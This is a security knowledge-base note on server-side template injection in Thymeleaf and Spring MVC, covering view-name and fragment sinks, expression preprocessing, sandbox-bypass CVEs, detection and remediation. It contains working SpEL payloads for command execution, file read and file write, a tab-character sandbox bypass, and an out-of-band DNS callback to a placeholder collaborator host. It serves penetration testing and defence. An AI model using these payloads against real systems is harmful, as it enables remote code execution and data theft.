# SSTI in Thymeleaf

Thymeleaf templates are ordinary HTML files that are almost never attacker-controlled — so exploitation instead abuses **Spring MVC view and fragment names**, and Thymeleaf's own **expression preprocessing** (`__${...}__`), to smuggle a Spring Expression Language payload into the engine's parser.

> [!warning] Authorised use only
> The payloads below execute Spring Expression Language against a live JVM and can create files or start processes. Run them only against systems you own or have explicit written authorisation to test. Prove impact with `${7*7}` and a benign out-of-band callback rather than a shell.

---

## Overview

Thymeleaf (`org.thymeleaf:thymeleaf` plus `thymeleaf-spring5` / `thymeleaf-spring6`) is the default server-side view technology in Spring Boot. Its expression syntax is deliberately *not* the same thing as the underlying expression engine:

| Form | Meaning |
| --- | --- |
| `${...}` | Variable expression — evaluated by **SpEL** when the Spring integration is in use |
| `*{...}` | Selection expression, relative to `th:object` |
| `#{...}` | Message (i18n) expression |
| `@{...}` | Link/URL expression |
| `~{...}` | **Fragment expression** |
| `[[${...}]]` / `[(${...})]` | Inlining — escaped and unescaped, respectively |
| `__${...}__` | **Preprocessing** — evaluated *before* the surrounding expression is parsed |

Because SpEL sits underneath `${...}`, anything that reaches Thymeleaf's parser can reference Java types with `T(...)`, construct objects with `new`, and resolve Spring beans with `@beanName`. That is the whole attack surface.

Two things make Thymeleaf different from [[SSTI-in-Freemarker]] and [[SSTI-in-Velocity]]:

1. **The template body is rarely the sink.** Templates are static `.html` resources on the classpath. The realistic sinks are the *view name* a controller returns and the *fragment selector* appended to it.
2. **A sandbox exists.** Thymeleaf runs certain contexts in *restricted expression evaluation mode*, and what that mode blocks has changed materially across versions — so the same payload can be inert on one minor release and critical on the next.

---

## Sink 1 — Spring view-name and fragment injection

The classic write-up of this is Veracode's "Spring View Manipulation Vulnerability"; the vulnerable controller shapes it identifies are:

```java
// Template path is tainted
@GetMapping("/path")
public String path(@RequestParam String lang) {
    return "user/" + lang + "/welcome";
}

// Fragment selector is tainted
@GetMapping("/fragment")
public String fragment(@RequestParam String section) {
    return "welcome :: " + section;
}

// No explicit view name -> Spring derives it from the request URI
@GetMapping("/doc/{document}")
public void getDocument(@PathVariable String document) {
    log.info("Retrieving " + document);
}
```

The third shape is the nastiest: a controller method returning `void` (or a `@ResponseBody`-less `ModelAndView` with no view set) lets Spring infer the view name from the request path, so **the URL itself becomes the view name** and reaches Thymeleaf's `ThymeleafView` name parser.

Spring's `ThymeleafView` resolves the view name as an expression before loading the template, which is where preprocessing fires.

---

## Sink 2 — expression preprocessing

The Thymeleaf manual documents preprocessing as: *"Preprocessed expressions are exactly like normal ones, but appear surrounded by a double underscore symbol (like `__${expression}__`)."* The preprocessed expression is evaluated first and its **result is substituted into the outer expression**, which is a textbook double-evaluation primitive.

That is why the canonical payload is wrapped the way it is:

```text
__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x
```

- `__${ ... }__` forces evaluation regardless of whatever prefix/suffix the controller concatenated around your input.
- `::` is Thymeleaf's fragment separator, so everything before it is treated as the template name and everything after as the fragment.
- `.x` is a throwaway fragment selector that keeps the name syntactically valid.

The payloads carried over from the general SSTI reference, unchanged:

```text
${7*7}
__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x
[[${T(java.lang.Runtime).getRuntime().exec('id')}]]
```

And the version that reads command output back, using Commons IO if it is on the classpath (it very often is, transitively):

```text
${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec('id').getInputStream())}
```

Veracode's write-ups of the two controller shapes above give these concrete requests:

```http
GET /path?lang=__${new%20java.util.Scanner(T(java.lang.Runtime).getRuntime().exec(%22id%22).getInputStream()).next()}__::.x HTTP/1.1
Host: target.example.net
```

```http
GET /doc/__${T(java.lang.Runtime).getRuntime().exec(%22touch%20executed%22)}__::.x HTTP/1.1
Host: target.example.net
```

The `new java.util.Scanner(...).next()` form matters: `Runtime.exec()` returns a `Process` whose `toString()` tells you nothing, so without a reader you get execution but no output — the same problem as in [[SSTI-in-Velocity]].

---

## Expression restrictions differ by version and by context

> [!important] Do not assume a payload's failure means "not vulnerable"
> Thymeleaf applies *restricted expression evaluation mode* in some contexts and not others, and the exact set of blocked constructs has changed across 3.0.x, 3.1.x, and the 3.1.4/3.1.5 security releases. Establish the target's precise version from the dependency tree or a stack trace before drawing conclusions.

**Where restricted mode applies.** Per the Thymeleaf 3.1 tutorial (Appendix D, "Restrictions on Expressions"), stricter evaluation is used for:

- preprocessing expressions (`__...__`)
- unescaped output (`th:utext`)
- event-handler attributes (all `th:on*`)
- fragment expressions (`~{...}`), including template and fragment names
- link/source attribute processors `th:href` and `th:src`

**What restricted mode is intended to block.** Public analysis of the 2026 sandbox-escape CVEs (Endor Labs' write-up of CVE-2026-40478) describes restricted mode as setting `restrictVariableAccess` and `restrictExternalAccess`, blocking `new`, `T(...)` type references, and `@beanName` bean references, and denying the `#ctx`, `#vars`, `#root`, `#this`, and `#execInfo` expression objects. This is analysis of the implementation, not advisory wording — treat it as a map of what to probe, not as a specification.

**What Thymeleaf 3.1 removed independently of the sandbox.** The `#request`, `#response`, `#session`, and `#servletContext` expression utility objects were removed in 3.1 (Thymeleaf issue #886), both for security and because they bound the engine to the `javax.*` Servlet API. Payloads that pivot through `#request.getSession()` therefore die on 3.1+ unless the application manually re-added those objects as context variables — which some Spring Boot 3 migration guides suggest, reintroducing the surface.

### Verified sandbox-escape CVEs

All three are confirmed against NVD and the vendor's GitHub Security Advisories. All three carry CVSS v3.1 **9.0 CRITICAL**, vector `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:C/C:H/I:H/A:H`, and CWE-917 with CWE-1336.

| CVE | Advisory | Published | Affected | Fixed in | Vendor description |
| --- | --- | --- | --- | --- | --- |
| CVE-2026-40477 | GHSA-r4v4-5mwr-2fwr | 2026-04-17 | `thymeleaf`, `thymeleaf-spring5`, `thymeleaf-spring6` ≤ 3.1.3.RELEASE | 3.1.4.RELEASE | *"fails to properly restrict the scope of accessible objects, allowing specific potentially sensitive objects to be reached from within a template"* |
| CVE-2026-40478 | GHSA-xjw8-8c5c-9r79 | 2026-04-17 | same, ≤ 3.1.3.RELEASE | 3.1.4.RELEASE | *"fails to properly neutralize specific syntax patterns that allow for the execution of unauthorized expressions"* |
| CVE-2026-41901 | GHSA-c9ph-gxww-7744 | 2026-05-12 | same, ≤ 3.1.4.RELEASE | 3.1.5.RELEASE | *"fails to properly neutralize specific constructs that allow this kind of expressions to be executed"* in *"specific sandboxed (restricted) contexts"* |

All three advisories share the same precondition, quoted verbatim: *"If an application developer passes unvalidated user input directly to the template engine, an unauthenticated remote attacker can bypass the library's protections to achieve Server-Side Template Injection (SSTI)."*

Endor Labs' public analysis of CVE-2026-40478 attributes the bypass to a mismatch between Thymeleaf's pre-check, which scanned for the literal `"new "` (keyword plus ASCII space `0x20`), and Spring's SpEL parser, which accepts any whitespace — tab `0x09`, newline, carriage return — between `new` and the class name. Their published proof of concept, with a **tab** character between `new` and `org`, is:

```text
[[${new	org.springframework.core.io.FileSystemResource('success.flag').getOutputStream()}]]
```

The side effect of constructing the `FileSystemResource` and calling `getOutputStream()` creates the file — no method invocation or stream close required. The technique generalises: whenever a sandbox is implemented as a *string pre-check* over an expression that a different parser will later re-tokenise, whitespace, comments, and Unicode normalisation are the first things to try. See [[SSTI-Sandbox-Escapes]].

---

## Worked example — implicit view name

A Spring Boot 3 service exposes a documentation viewer:

```java
@Controller
public class DocsController {
    @GetMapping("/doc/{document}")
    public void getDocument(@PathVariable String document) {
        log.info("Retrieving {}", document);
    }
}
```

Step 1 — establish that the URL segment reaches the expression parser:

```http
GET /doc/__$%7B7*7%7D__::.x HTTP/1.1
Host: docs.internal.example.net
Accept: text/html
```

```http
HTTP/1.1 500 Internal Server Error
Content-Type: text/html;charset=UTF-8

... Error resolving template [49], template might not exist ...
```

The error naming template **`49`** rather than `__${7*7}__` is the proof: the preprocessing expression was evaluated and its result became the template name. This is a clean, non-destructive confirmation and is exactly the finding to screenshot for a report.

Step 2 — fingerprint version and context without executing anything:

```http
GET /doc/__$%7B%23locale%7D__::.x HTTP/1.1
Host: docs.internal.example.net
```

A 500 naming template `en_GB` confirms SpEL evaluation with an expression object still reachable; a 500 complaining that `#locale` cannot be resolved narrows the version and the restriction set.

Step 3 — out-of-band proof of execution, no file written, no shell:

```http
GET /doc/__$%7BT(java.lang.Runtime).getRuntime().exec(new%20String%5B%5D%7B%22%2Fbin%2Fsh%22,%22-c%22,%22nslookup%20%24(hostname).oob.example-collab.net%22%7D)%7D__::.x HTTP/1.1
Host: docs.internal.example.net
```

Decoded:

```text
__${T(java.lang.Runtime).getRuntime().exec(new String[]{"/bin/sh","-c","nslookup $(hostname).oob.example-collab.net"})}__::.x
```

A DNS lookup for `docs-prod-01.oob.example-collab.net` at your collaborator proves RCE and identifies the host. Use the `String[]` form rather than a single string — `Runtime.exec(String)` splits on whitespace and does not invoke a shell, so `$(...)` and pipes would be passed as literal arguments.

---

## Impact

| Outcome | Mechanism | Typical severity |
| --- | --- | --- |
| Remote code execution as the app user | `T(java.lang.Runtime).getRuntime().exec(...)` reached through preprocessing | Critical |
| Arbitrary file write | `new org.springframework.core.io.FileSystemResource(...).getOutputStream()` | Critical |
| Arbitrary file read | `new java.util.Scanner(new java.io.File('/etc/passwd')).useDelimiter('\\A').next()` | Critical |
| Spring bean access / privilege abuse | `@beanName` references reaching service beans and `DataSource`s | High |
| Configuration and secret disclosure | `T(java.lang.System).getenv()`, `T(java.lang.System).getProperties()` | High |
| Template-path enumeration | Error messages naming the resolved template | Low, but confirms the vulnerability cleanly |

---

## Detection

**Testing (offensive).**

- The **500 error naming the evaluated result as a missing template** (`Error resolving template [49]`) is the highest-signal, lowest-risk confirmation available for this engine. Look for it before trying anything heavier.
- Test every controller that returns a `String` view name, returns `void`, or builds a fragment selector — not just parameters that appear in rendered output. Views resolved from `@PathVariable`s are frequently the only reachable sink.
- If `T(...)` and `new` are blocked, you are in restricted mode. Do not stop: probe whitespace, comment, and Unicode variants around the blocked keyword, and check the target's exact Thymeleaf version against the CVE table above.
- Distinguish Thymeleaf from other `${...}` engines: `${7*7}` alone is ambiguous, but `__${7*7}__::.x` producing a *template-not-found* error for `49` is Thymeleaf-specific. See [[Detecting-SSTI]].

**Defensive detection.**

- Alert on request paths and parameters containing `__${`, `}__::`, `[[${`, `[(${`, `~{`, `T(`, `@beanName`-style references, and `new␉` (keyword followed by a non-space whitespace character — that last one is a direct signature for the CVE-2026-40478 class of bypass).
- Stack traces or 500 bodies containing `org.thymeleaf.exceptions.TemplateInputException`, `TemplateProcessingException`, `org.springframework.expression.spel.SpelEvaluationException`, or `Error resolving template` are all indicators that user input reached the parser.
- `SpelParseException` / `EL1008E` style messages in logs for values that should never be expressions.
- Dependency scanning: flag any service with `org.thymeleaf:thymeleaf*` below **3.1.5.RELEASE**, and treat controllers with `void` return types or concatenated view names as high-priority review targets — a grep-able pattern for [[Source-Code-Review-Methodology]].
- Runtime signals that survive every syntax bypass: the JVM forking `sh`/`cmd.exe`, unexpected egress from the render thread, and new files appearing under the application's working directory or webroot.

---

## Remediation

1. **Never build a view name or fragment selector from request data.** Return literal view names, or map user input through an explicit allow-list:

   ```java
   private static final Map<String, String> VIEWS =
       Map.of("en", "user/en/welcome", "fr", "user/fr/welcome");

   @GetMapping("/path")
   public String path(@RequestParam String lang) {
       return VIEWS.getOrDefault(lang, "user/en/welcome");
   }
   ```

2. **Avoid `void` and implicit view names.** A controller that returns `void` hands Spring the request URI as the view name. Return an explicit `String` view name, a `ResponseEntity`, or annotate with `@ResponseBody`.
3. **Upgrade to Thymeleaf 3.1.5.RELEASE or later** so the three verified sandbox bypasses above are patched, and keep `thymeleaf-spring5`/`thymeleaf-spring6` on the same version as the core artifact.
4. **Do not re-add the removed servlet expression objects.** Thymeleaf 3.1 removed `#request`, `#response`, `#session`, and `#servletContext` deliberately; re-registering them as context variables to ease a Spring Boot 3 migration restores a documented attack surface. Bind only the specific values a template needs.
5. **Do not treat restricted mode as a boundary.** It is a hardening layer whose bypasses are an active research area, not a sandbox you can safely put untrusted input behind. The control is rule 1.
6. **Prefer `th:text` over `th:utext`,** and never place user-controlled data inside `th:on*` handlers or `th:href`/`th:src` values without an allow-list.
7. **Contain the blast radius.** Unprivileged service account, read-only container filesystem, and egress allow-listing, so a successful escape yields far less.

---

## References

- [Thymeleaf 3.1 tutorial — "Using Thymeleaf" (§4.15 Preprocessing, §12 Inlining, Appendix D Expression Restrictions)](https://www.thymeleaf.org/doc/tutorials/3.1/usingthymeleaf.html)
- [GHSA-r4v4-5mwr-2fwr — CVE-2026-40477](https://github.com/thymeleaf/thymeleaf/security/advisories/GHSA-r4v4-5mwr-2fwr)
- [GHSA-xjw8-8c5c-9r79 — CVE-2026-40478](https://github.com/thymeleaf/thymeleaf/security/advisories/GHSA-xjw8-8c5c-9r79)
- [GHSA-c9ph-gxww-7744 — CVE-2026-41901](https://github.com/thymeleaf/thymeleaf/security/advisories/GHSA-c9ph-gxww-7744)
- [NVD — CVE-2026-40478](https://nvd.nist.gov/vuln/detail/CVE-2026-40478)
- [Veracode — Spring View Manipulation Vulnerability](https://www.veracode.com/blog/secure-development/spring-view-manipulation-vulnerability/)
- [Endor Labs — analysis of CVE-2026-40478 (whitespace bypass of Thymeleaf's expression sandbox)](https://www.endorlabs.com/learn/its-about-thyme-how-a-whitespace-character-broke-thymeleafs-expression-sandbox-cve-2026-40478)
- [Thymeleaf issue #886 — remove web-API based expression utility objects](https://github.com/thymeleaf/thymeleaf/issues/886)
- [PortSwigger Web Security Academy — Server-side template injection](https://portswigger.net/web-security/server-side-template-injection)

---

## Related

- [[Server-Side-Template-Injection(SSTI)]] — the hub note covering the whole SSTI class and engine-fingerprinting flow.
- [[Detecting-SSTI]] — how to tell Thymeleaf apart from the other `${...}` engines.
- [[SSTI-in-Freemarker]] — the Java engine where the template source itself is the sink.
- [[SSTI-in-Velocity]] — Java engine exploited through reflection rather than SpEL type references.
- [[SSTI-Sandbox-Escapes]] — the string-pre-check versus real-parser mismatch that these CVEs exemplify.
- [[SSTI-Tooling]] — automating detection across view names and fragment selectors.
- [[JNDI-Injection-and-Log4Shell]] — another Spring-ecosystem case of attacker text reaching an expression evaluator.
- [[OS-Command-Injection]] — the primitive that `T(java.lang.Runtime).getRuntime().exec` delivers.
- [[Source-Code-Review-Methodology]] — reviewing controllers for concatenated view names and `void` handlers.
